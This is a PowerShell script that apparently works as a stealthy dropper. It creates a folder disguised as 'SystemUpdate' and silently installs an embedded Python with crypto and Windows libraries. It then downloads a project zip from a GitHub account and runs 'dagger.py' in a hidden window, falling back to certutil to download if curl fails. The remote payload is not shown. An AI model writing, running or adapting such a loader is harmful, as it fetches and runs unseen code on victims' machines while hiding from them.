# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" # YOUR PYTHON APP ZIP
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

# Using ProgramData for stability
$BasePath = "C:\ProgramData\SystemUpdate"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Helper for downloading
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { return }
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error
    if ($LASTEXITCODE -ne 0) { certutil.exe -urlcache -f "$Url" "$Dest" | Out-Null }
}

# 2. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
Download-File -Url $PythonUrl -Dest $PyZip
Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
Remove-Item $PyZip -Force

$PythonExe = "$PythonPath\python.exe"

# 3. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath

# Install pip silently
Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden

# Enable 'site' in ._pth
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $NewContent = $Content -replace '#\s*import site', 'import site'
    Set-Content -Path $PthFile.FullName -Value $NewContent
}

# Install required libraries (requests, cryptography, pywin32)
Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Hidden

# 4. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force

# 5. Run Application
$TargetScript = "$ProjectPath\$EntryScript"
Set-Location $ProjectPath

# Run the script hidden
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Hidden